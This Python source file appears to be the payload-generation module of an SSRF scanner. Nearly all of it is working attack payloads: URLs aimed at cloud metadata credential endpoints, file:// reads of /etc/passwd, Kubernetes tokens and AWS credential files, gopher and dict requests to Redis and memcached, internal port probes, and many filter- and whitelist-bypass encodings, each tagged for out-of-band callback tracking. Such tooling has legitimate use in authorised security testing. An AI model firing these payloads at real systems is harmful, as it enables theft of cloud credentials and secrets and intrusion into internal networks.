import random
import string
import uuid
from urllib.parse import urlparse
from typing import List, Dict, Optional
from utils.config import Config
from utils.logger import setup_logger

logger = setup_logger()


class PayloadGenerator:
    
    def __init__(self, oob_domain: str = None, enable_oob_payloads: bool = True):
        self.oob_domain = oob_domain or Config.OOB_DOMAIN
        self.cloud_endpoints = Config.CLOUD_METADATA_ENDPOINTS
        self.internal_ips = Config.INTERNAL_IP_RANGES
        self._variant_counter = 0
        self.enable_oob_payloads = enable_oob_payloads
    
    def generate_unique_id(self, length: int = 8) -> str:
        return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))

    def generate_session_id(self, length: int = 10) -> str:
        return self.generate_unique_id(length=length)

    def generate_payload_id(self) -> str:
        return uuid.uuid4().hex[:12]

    def _next_variant_id(self) -> str:
        self._variant_counter += 1
        return f"v{self._variant_counter:04d}"

    def _build_callback_fingerprint(self, payload_id: str, session_id: str, variant_id: str) -> Dict[str, str]:
        host = f"{payload_id}.{session_id}.{self.oob_domain}"
        path = f"/{payload_id}"
        query = f"v={variant_id}"
        return {
            "host": host,
            "path": path,
            "query": query,
            "url": f"http://{host}{path}?{query}",
            "url_tls": f"https://{host}{path}?{query}",
            "url_scheme_relative": f"//{host}{path}?{query}",
        }

    def _mk_payload_entry(
        self,
        payload: str,
        category: str,
        session_id: str,
        injection_point: str,
        param_name: Optional[str] = None,
        provider: Optional[str] = None,
        protocol: Optional[str] = None,
    ) -> Dict:
        payload_id = self.generate_payload_id()
        variant_id = self._next_variant_id()
        callback_fp = self._build_callback_fingerprint(payload_id, session_id, variant_id)
        return {
            "payload": payload,
            "category": category,
            "payload_id": payload_id,
            "session_id": session_id,
            "variant_id": variant_id,
            "injection_point": injection_point,
            "param_name": param_name,
            "provider": provider,
            "protocol": protocol,
            "callback_fingerprint": callback_fp,
            # Backward compatibility
            "unique_id": payload_id,
        }

    def generate_identity_callback_payloads(
        self,
        session_id: str,
        injection_point: str,
        param_name: Optional[str] = None,
    ) -> List[Dict]:
        if not self.enable_oob_payloads:
            return []
        variants: List[Dict] = []
        for flavor in ["url", "url_tls", "url_scheme_relative"]:
            pid = self.generate_payload_id()
            vid = self._next_variant_id()
            fp = self._build_callback_fingerprint(pid, session_id, vid)
            payload = fp[flavor]
            variants.append(
                {
                    "payload": payload,
                    "category": "external_callback",
                    "payload_id": pid,
                    "session_id": session_id,
                    "variant_id": vid,
                    "injection_point": injection_point,
                    "param_name": param_name,
                    "protocol": "http",
                    "callback_fingerprint": fp,
                    "unique_id": pid,
                }
            )
        return variants
    
    def generate_external_callback_payloads(self, unique_id: str = None) -> List[str]:
        if not unique_id:
            unique_id = self.generate_unique_id()
        
        payloads = [
            f"http://{unique_id}.{self.oob_domain}",
            f"https://{unique_id}.{self.oob_domain}",
            f"http://{unique_id}.{self.oob_domain}/callback",
            f"http://{unique_id}.{self.oob_domain}/?id={unique_id}",
            f"//{unique_id}.{self.oob_domain}",  # Protocol-relative
            f"http://{unique_id}.{self.oob_domain}:80",
            f"https://{unique_id}.{self.oob_domain}:443",
        ]
        
        return payloads
    
    def generate_localhost_payloads(self) -> List[str]:
        payloads = [
            "http://127.0.0.1",
            "http://localhost",
            "http://127.0.0.1:80",
            "http://127.0.0.1:8080",
            "http://127.0.0.1:3000",
            "http://127.0.0.1:8000",
            "http://localhost:80",
            "http://localhost:8080",
            "http://0.0.0.0",
            "http://0.0.0.0:80",
            "http://[::1]",  # IPv6 localhost
            "http://[::1]:80",
        ]
        
        common_ports = [22, 25, 53, 80, 135, 139, 443, 445, 3306, 3389, 5432, 6379, 8080, 8443]
        for port in common_ports:
            payloads.extend([
                f"http://127.0.0.1:{port}",
                f"http://localhost:{port}",
            ])
        
        return payloads
    
    def generate_internal_ip_payloads(self) -> List[str]:
        payloads = []
        
        internal_ranges = [
            ("10.0.0.1", "10.255.255.255"),
            ("172.16.0.1", "172.31.255.255"),
            ("192.168.0.1", "192.168.255.255"),
        ]
        
        sample_ips = [
            "10.0.0.1",
            "10.0.0.2",
            "172.16.0.1",
            "192.168.1.1",
            "192.168.0.1",
            "169.254.169.254",  # Cloud metadata
        ]
        
        for ip in sample_ips:
            payloads.extend([
                f"http://{ip}",
                f"http://{ip}:80",
                f"http://{ip}:8080",
            ])
        
        return payloads
    
    def generate_cloud_metadata_payloads(self) -> List[Dict[str, str]]:
        payloads = []
        
        for provider, endpoint in self.cloud_endpoints.items():
            payloads.append({
                'provider': provider,
                'payload': endpoint,
                'type': 'cloud_metadata'
            })
            
            if provider == 'aws':
                payloads.extend([
                    {
                        'provider': 'aws',
                        'payload': 'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
                        'type': 'cloud_metadata'
                    },
                    {
                        'provider': 'aws',
                        'payload': 'http://169.254.169.254/latest/user-data',
                        'type': 'cloud_metadata'
                    },
                ])
            elif provider == 'azure':
                payloads.extend([
                    {
                        'provider': 'azure',
                        'payload': 'http://169.254.169.254/metadata/identity?api-version=2018-02-01',
                        'type': 'cloud_metadata'
                    },
                ])
        
        return payloads

    def generate_file_payloads(self) -> List[str]:
        return [
            "file:///etc/passwd",
            "file:///proc/self/environ",
            "file:///var/run/secrets/kubernetes.io/serviceaccount/token",
            "file:///root/.aws/credentials",
            "file:///home/app/.aws/credentials",
        ]

    def build_gopher_payload(self, host: str, port: int, raw: str) -> str:
        encoded = "".join([f"%{ord(c):02x}" for c in raw])
        return f"gopher://{host}:{port}/_{encoded}"

    def generate_gopher_payloads(self) -> List[str]:
        redis_ping = "*1\r\n$4\r\nPING\r\n"
        redis_info = "*1\r\n$4\r\nINFO\r\n"
        http_get = "GET / HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n"
        return [
            self.build_gopher_payload("127.0.0.1", 6379, redis_ping),
            self.build_gopher_payload("127.0.0.1", 6379, redis_info),
            self.build_gopher_payload("127.0.0.1", 80, http_get),
            self.build_gopher_payload("127.0.0.1", 8080, http_get),
        ]

    def generate_dict_payloads(self) -> List[str]:
        return [
            "dict://127.0.0.1:11211/stats",
            "dict://localhost:11211/stats",
            "dict://127.0.0.1:6379/info",
        ]

    def generate_ftp_payloads(self) -> List[str]:
        return [
            "ftp://127.0.0.1/",
            "ftp://localhost/",
            "ftp://127.0.0.1:21/",
        ]

    def _infer_sink_profile(self, param_name: str, param_value: str, param_context: Optional[Dict] = None) -> str:
        param_context = param_context or {}
        hint = param_context.get("sink_hint")
        if hint:
            return hint
        name = (param_name or "").lower()
        value = str(param_value or "")
        if any(token in name for token in ["host", "domain", "server"]):
            return "hostname_only"
        if any(token in name for token in ["path", "image", "file", "avatar", "template"]):
            return "resource_path"
        if value and "://" not in value and "." in value and "/" not in value:
            return "hostname_only"
        return "full_url"

    def _adapt_payload_to_sink(self, payload_entry: Dict, sink_profile: str) -> Dict:
        payload = payload_entry.get("payload", "")
        adapted = dict(payload_entry)
        adapted["sink_profile"] = sink_profile
        if sink_profile == "hostname_only":
            try:
                host = urlparse(payload).hostname if "://" in payload or payload.startswith("//") else payload.split("/", 1)[0]
                if host:
                    adapted["payload"] = host
            except Exception:
                pass
        elif sink_profile == "resource_path":
            if "://" in payload:
                parsed = urlparse(payload)
                adapted["payload"] = parsed.path or "/"
        elif sink_profile == "body_url":
            adapted["body_transport_hint"] = "structured"
        return adapted

    def _sink_select(self, payloads: List[Dict], sink_profile: str) -> List[Dict]:
        preferred = []
        secondary = []
        for item in payloads:
            category = item.get("category")
            protocol = item.get("protocol")
            if sink_profile == "hostname_only":
                if protocol == "http" or category in {"external_callback", "internal_ip", "cloud_metadata", "localhost"}:
                    preferred.append(self._adapt_payload_to_sink(item, sink_profile))
                else:
                    secondary.append(self._adapt_payload_to_sink(item, sink_profile))
            elif sink_profile == "resource_path":
                if category in {"file_protocol", "localhost"}:
                    preferred.append(self._adapt_payload_to_sink(item, sink_profile))
                else:
                    secondary.append(self._adapt_payload_to_sink(item, sink_profile))
            else:
                preferred.append(self._adapt_payload_to_sink(item, sink_profile))
        return preferred + secondary
    
    def generate_filter_bypass_payloads(self, unique_id: str = None) -> List[str]:
        if not self.enable_oob_payloads:
            return []
        if not unique_id:
            unique_id = self.generate_unique_id()
        
        target = f"{unique_id}.{self.oob_domain}"
        
        payloads = [
            f"http://[::ffff:127.0.0.1]",
            f"http://[::ffff:7f00:1]",
            
            f"http://2130706433",  # 127.0.0.1 in decimal
            f"http://3232235521",  # 192.168.0.1 in decimal
            
            f"http://0177.0.0.1",  # 127.0.0.1 in octal
            f"http://017700000001",  # 127.0.0.1 in octal (alternative)
            
            f"http://0x7f.0x00.0x00.0x01",  # 127.0.0.1 in hex
            f"http://0x7f000001",  # 127.0.0.1 in hex (alternative)
            
            f"http://127.1",
            f"http://127.0.1",
            
            f"http://127%2e0%2e0%2e1",
            f"http://127%252e0%252e0%252e1",  # Double encoding
            f"http://127%2E0%2E0%2E1",  # Upper case encoding
            
            f"http://{target}",
            f"http://{target}:80@127.0.0.1",
            f"http://127.0.0.1#{target}",
            
            f"http://{target}",
            f"http://localhost.{target}",
            f"http://127.0.0.1.{target}",
            
            f"http://{target}",
            f"http://subdomain.{target}",
            
            f"http://{target}:80",
            f"http://{target}:443",
            f"http://{target}:8080",
            
            f"http://{target}/",
            f"http://{target}/?",
            f"http://{target}/#",
            f"http://{target}/test",
        ]
        
        return payloads
    
    def generate_whitelist_bypass_payloads(self, whitelist_domain: str = None, target: str = "127.0.0.1") -> List[str]:
        if not whitelist_domain:
            whitelist_domain = "example.com"
        
        payloads = [
            f"http://{target}%2523@{whitelist_domain}/",
            f"http://{target}%2523@{whitelist_domain}/admin",
            f"http://localhost%2523@{whitelist_domain}/",
            f"http://localhost%2523@{whitelist_domain}/admin",
            f"http://127.0.0.1%2523@{whitelist_domain}/",
            f"http://127.0.0.1%2523@{whitelist_domain}/admin",
            
            f"http://username%2523@{whitelist_domain}/",
            f"http://username%2523@{whitelist_domain}/admin",
            f"http://user%2523@{whitelist_domain}/",
            f"http://user%2523@{whitelist_domain}/admin",
            f"http://admin%2523@{whitelist_domain}/",
            f"http://admin%2523@{whitelist_domain}/admin",
            
            f"http://{target}#{whitelist_domain}/admin",
            f"http://{target}%23{whitelist_domain}/admin",
            f"http://localhost#{whitelist_domain}/admin",
            f"http://127.0.0.1#{whitelist_domain}/admin",
            
            f"http://{target}@{whitelist_domain}/admin",
            f"http://localhost@{whitelist_domain}/admin",
            f"http://127.0.0.1@{whitelist_domain}/admin",
            f"http://{whitelist_domain}@{target}/admin",
            f"http://username@{whitelist_domain}/",
            f"http://username@{whitelist_domain}/admin",
            
            f"http://{whitelist_domain}/../admin",
            f"http://{whitelist_domain}/%2e%2e/admin",
            f"http://{whitelist_domain}/%2fadmin",
            f"http://{whitelist_domain}%2fadmin",
            
            f"http://{whitelist_domain}/admin",
            f"http://{whitelist_domain}:80/admin",
            f"http://{whitelist_domain}:8080/admin",
            
            f"http://{target}@{whitelist_domain}#/admin",
            f"http://{whitelist_domain}@{target}/admin",
            f"http://{target}%40{whitelist_domain}/admin",
            f"http://{whitelist_domain}%40{target}/admin",
            
            f"http://{target}%23{whitelist_domain}/admin",
            f"http://{target}%2523{whitelist_domain}/admin",  # Double encoding
            f"http://{target}%40{whitelist_domain}/admin",
            f"http://{target}%2540{whitelist_domain}/admin",  # Double encoding
            
            f"http://{whitelist_domain}@127.0.0.1/admin",
            f"http://{whitelist_domain}@localhost/admin",
            f"http://127.0.0.1@{whitelist_domain}/admin",
            f"http://localhost@{whitelist_domain}/admin",
            
            f"http://{whitelist_domain}:80@127.0.0.1/admin",
            f"http://{whitelist_domain}:8080@127.0.0.1/admin",
            f"http://127.0.0.1:80@{whitelist_domain}/admin",
            
            f"http://{whitelist_domain}/admin",
            f"http://{whitelist_domain}/?admin",
            f"http://{whitelist_domain}/#admin",
            
            f"http://{target}.{whitelist_domain}/admin",
            f"http://localhost.{whitelist_domain}/admin",
            f"http://127.0.0.1.{whitelist_domain}/admin",
        ]
        
        return payloads
    
    def generate_all_payloads(self, unique_id: str = None, protocols: Optional[List[str]] = None) -> List[Dict]:
        session_id = unique_id or self.generate_session_id()
        protocols = protocols or ["http", "file", "gopher", "dict", "ftp"]
        all_payloads = []

        all_payloads.extend(
            self.generate_identity_callback_payloads(session_id, injection_point="query")
        )
        
        for payload in self.generate_localhost_payloads():
            all_payloads.append(self._mk_payload_entry(payload, 'localhost', session_id, injection_point="query", protocol="http"))
        
        for payload in self.generate_internal_ip_payloads():
            all_payloads.append(self._mk_payload_entry(payload, 'internal_ip', session_id, injection_point="query", protocol="http"))
        
        for payload_dict in self.generate_cloud_metadata_payloads():
            all_payloads.append(self._mk_payload_entry(payload_dict['payload'], 'cloud_metadata', session_id, injection_point="query", provider=payload_dict.get('provider'), protocol="http"))
        
        for payload in self.generate_filter_bypass_payloads(session_id):
            all_payloads.append(
                self._mk_payload_entry(
                    payload,
                    'filter_bypass',
                    session_id,
                    injection_point="query",
                    protocol="http",
                )
            )
        
        for payload in self.generate_whitelist_bypass_payloads():
            all_payloads.append(self._mk_payload_entry(payload, 'whitelist_bypass', session_id, injection_point="query", protocol="http"))

        if "file" in protocols:
            for payload in self.generate_file_payloads():
                all_payloads.append({
                    **self._mk_payload_entry(payload, "file_protocol", session_id, injection_point="query", protocol="file"),
                })
        if "gopher" in protocols:
            for payload in self.generate_gopher_payloads():
                all_payloads.append({
                    **self._mk_payload_entry(payload, "gopher_protocol", session_id, injection_point="query", protocol="gopher"),
                })
        if "dict" in protocols:
            for payload in self.generate_dict_payloads():
                all_payloads.append({
                    **self._mk_payload_entry(payload, "dict_protocol", session_id, injection_point="query", protocol="dict"),
                })
        if "ftp" in protocols:
            for payload in self.generate_ftp_payloads():
                all_payloads.append({
                    **self._mk_payload_entry(payload, "ftp_protocol", session_id, injection_point="query", protocol="ftp"),
                })
        
        return all_payloads
    
    def generate_for_param(
        self,
        param_name: str,
        param_value: str,
        unique_id: str = None,
        whitelist_domain: str = None,
        protocols: Optional[List[str]] = None,
        param_mode: str = "auto",
        param_context: Optional[Dict] = None,
    ) -> List[Dict]:
        session_id = unique_id or self.generate_session_id()
        protocols = protocols or ["http", "file", "gopher", "dict", "ftp"]
        
        payloads = []
        
        detected_whitelist = None
        if param_value and isinstance(param_value, str):
            import re
            url_pattern = r'https?://([^/?#:]+)'
            match = re.search(url_pattern, param_value)
            if match:
                detected_whitelist = match.group(1)
        
        if whitelist_domain or detected_whitelist:
            whitelist = whitelist_domain or detected_whitelist
            for payload in self.generate_whitelist_bypass_payloads(whitelist, target="127.0.0.1"):
                p = self._mk_payload_entry(payload, 'whitelist_bypass', session_id, injection_point="param", param_name=param_name, protocol="http")
                p['whitelist_domain'] = whitelist
                payloads.append(p)
            for payload in self.generate_whitelist_bypass_payloads(whitelist, target="localhost"):
                p = self._mk_payload_entry(payload, 'whitelist_bypass', session_id, injection_point="param", param_name=param_name, protocol="http")
                p['whitelist_domain'] = whitelist
                payloads.append(p)
        
        param_lower = param_name.lower()
        sink_profile = self._infer_sink_profile(param_name, param_value, param_context)
        
        if any(keyword in param_lower for keyword in ['url', 'uri', 'redirect', 'callback', 'endpoint']):
            payloads.extend(
                self.generate_identity_callback_payloads(
                    session_id,
                    injection_point="param",
                    param_name=param_name,
                )
            )

            for payload in self.generate_internal_ip_payloads()[:6]:
                payloads.append(self._mk_payload_entry(payload, "internal_ip", session_id, injection_point="param", param_name=param_name, protocol="http"))

            for payload_dict in self.generate_cloud_metadata_payloads()[:5]:
                payloads.append(
                    self._mk_payload_entry(
                        payload_dict["payload"],
                        "cloud_metadata",
                        session_id,
                        injection_point="param",
                        param_name=param_name,
                        provider=payload_dict.get("provider"),
                        protocol="http",
                    )
                )

            if "file" in protocols:
                for payload in self.generate_file_payloads():
                    payloads.append({
                        **self._mk_payload_entry(payload, "file_protocol", session_id, injection_point="param", param_name=param_name, protocol="file"),
                    })
            if "gopher" in protocols:
                for payload in self.generate_gopher_payloads():
                    payloads.append({
                        **self._mk_payload_entry(payload, "gopher_protocol", session_id, injection_point="param", param_name=param_name, protocol="gopher"),
                    })
            if "dict" in protocols:
                for payload in self.generate_dict_payloads():
                    payloads.append({
                        **self._mk_payload_entry(payload, "dict_protocol", session_id, injection_point="param", param_name=param_name, protocol="dict"),
                    })
            if "ftp" in protocols:
                for payload in self.generate_ftp_payloads():
                    payloads.append({
                        **self._mk_payload_entry(payload, "ftp_protocol", session_id, injection_point="param", param_name=param_name, protocol="ftp"),
                    })
        
        if any(keyword in param_lower for keyword in ['image', 'file', 'path', 'source']):
            for payload in self.generate_localhost_payloads()[:10]:
                payloads.append({
                    **self._mk_payload_entry(payload, 'localhost', session_id, injection_point="param", param_name=param_name, protocol="http"),
                })
            
            for payload in self.generate_filter_bypass_payloads(session_id)[:10]:
                payloads.append(self._mk_payload_entry(payload, 'filter_bypass', session_id, injection_point="param", param_name=param_name, protocol="http"))
        
        if param_mode == "hostname_only":
            sink_profile = "hostname_only"

        if not payloads:
            sample_payloads = self.generate_all_payloads(unique_id, protocols=protocols)
            categories = {}
            for p in sample_payloads:
                cat = p['category']
                if cat not in categories:
                    categories[cat] = []
                if len(categories[cat]) < 3:
                    categories[cat].append(p)
            
            for cat_payloads in categories.values():
                payloads.extend(cat_payloads)
        payloads = self._sink_select(payloads, sink_profile)
        return payloads
